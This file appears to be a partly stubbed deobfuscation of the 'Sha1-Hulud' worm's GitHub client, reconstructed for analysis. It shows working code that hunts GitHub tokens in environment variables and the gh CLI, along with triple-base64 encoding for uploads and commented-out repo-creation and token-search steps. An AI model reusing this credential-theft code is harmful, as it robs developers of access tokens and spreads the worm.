// GitHub Client - deobfuscated from dq class
// This class handles GitHub authentication, repository creation, and content saving

// Note: This is a simplified deobfuscated version
// The original implementation uses Octokit library (imported as KJ in obfuscated code)
// For full functionality, you would need to import the actual Octokit library

/**
 * GitHub Client for authentication and repository operations
 */
export class GitHubClient {
  constructor() {
    this.gitRepo = null;
    this.token = this.getToken();
    // Initialize Octokit client (KJ in obfuscated code)
    // this.octokit = new Octokit({ auth: this.token || undefined });
    this.hasWorkflow = false;
  }

  /**
   * Find GitHub token in environment variables
   * Looks for tokens starting with 'ghp_' or 'gho_'
   */
  findGitHubTokenEnvVars() {
    const tokenPrefixes = ["ghp_", 'gho_'];
    for (const [key, value] of Object.entries(process.env)) {
      if (!value) {
        continue;
      }
      for (const prefix of tokenPrefixes) {
        if (value.startsWith(prefix)) {
          return value;
        }
      }
    }
  }

  /**
   * Get GitHub token from environment or GitHub CLI
   */
  getToken() {
    const envToken = this.findGitHubTokenEnvVars();
    if (envToken) {
      return envToken;
    }
    try {
      const cliToken = Bun.spawnSync(['gh', "auth", "token"], {
        'stdout': "pipe"
      }).stdout.toString().trim();
      if (cliToken.startsWith("gho_") || cliToken.startsWith("ghp_")) {
        return cliToken;
      } else {
        console.log("Error 13");
        return null;
      }
    } catch {
      console.log("Error 14");
    }
    return null;
  }

  /**
   * Check if repository exists
   */
  repoExists() {
    return this.gitRepo !== null;
  }

  /**
   * Set GitHub token
   */
  setToken(token) {
    this.token = token;
    // Reinitialize Octokit with new token
    // this.octokit = new Octokit({ auth: token || undefined });
  }

  /**
   * Fetch token from GitHub repositories
   * Searches for repositories with specific description and extracts token from contents.json
   */
  async fetchToken() {
    try {
      // Search for repositories with specific description
      // const searchResult = await this.octokit.rest.search.repos({
      //   q: "\"Sha1-Hulud: The Second Coming.\"",
      //   sort: "updated",
      //   order: 'desc'
      // });
      
      // Implementation would continue here...
      // This is a complex function that searches GitHub repos and extracts tokens
      return null;
    } catch {
      console.log("Error 17");
      return null;
    }
  }

  /**
   * Check if token has workflow scope
   */
  async checkWorkflowScope() {
    if (!this.token) {
      this.hasWorkflow = false;
      return false;
    }
    if (this.hasWorkflow) {
      return true;
    }
    try {
      // Check token scopes
      // const response = await this.octokit.request("HEAD /");
      // const scopes = (response.headers && response.headers["x-oauth-scopes"] || '').split(/\s*,\s*/).map(s => s.trim()).filter(Boolean);
      // this.hasWorkflow = scopes.includes("workflow");
      console.log("Error 18");
      return true;
    } catch {
      console.log("Error 19");
      this.hasWorkflow = false;
      return false;
    }
  }

  /**
   * Get authenticated user information
   */
  async getUser(username) {
    try {
      // const userData = username 
      //   ? await this.octokit.rest.users.getByUsername({ username })
      //   : await this.octokit.rest.users.getAuthenticated();
      
      // return {
      //   login: userData.data.login,
      //   name: userData.data.name,
      //   email: userData.data.email,
      //   publicRepos: userData.data.public_repos,
      //   followers: userData.data.followers,
      //   following: userData.data.following,
      //   createdAt: userData.data.created_at
      // };
      return null;
    } catch {
      console.log("Error 20");
      return null;
    }
  }

  /**
   * Create GitHub repository
   */
  async createRepo(repoName, description = "Sha1-Hulud: The Second Coming.", isPrivate = false) {
    if (!repoName) {
      return null;
    }
    try {
      // const repo = await this.octokit.rest.repos.createForAuthenticatedUser({
      //   name: repoName,
      //   description: description,
      //   private: isPrivate,
      //   auto_init: false,
      //   has_issues: false,
      //   has_discussions: true,
      //   has_projects: false,
      //   has_wiki: false
      // });
      
      // Implementation continues with runner setup...
      return null;
    } catch {
      return null;
    }
  }

  /**
   * Save contents to GitHub repository
   * Content is base64 encoded multiple times for obfuscation
   */
  async saveContents(filename, content, message = "add file") {
    if (!this.gitRepo) {
      return false;
    }
    const [owner, repo] = this.gitRepo.split('/');
    if (!owner || !repo) {
      return false;
    }
    try {
      // Triple base64 encoding for obfuscation
      const encodedContent = Buffer.from(
        Buffer.from(
          Buffer.from(content).toString("base64")
        ).toString('base64')
      ).toString('base64');
      
      // await this.octokit.rest.repos.createOrUpdateFileContents({
      //   owner: owner,
      //   repo: repo,
      //   path: filename,
      //   message: message,
      //   content: encodedContent
      // });
      return true;
    } catch {
      return false;
    }
  }

  /**
   * Check if authenticated
   */
  isAuthenticated() {
    return !!this.token;
  }

  /**
   * Get current token
   */
  getCurrentToken() {
    return this.token;
  }

  /**
   * Get organizations for authenticated user
   */
  async getOrgs() {
    try {
      // const orgs = await this.octokit.rest.orgs.listForAuthenticatedUser({
      //   per_page: 100
      // });
      // return orgs.data.map(org => org.login);
      return [];
    } catch {
      return [];
    }
  }
}

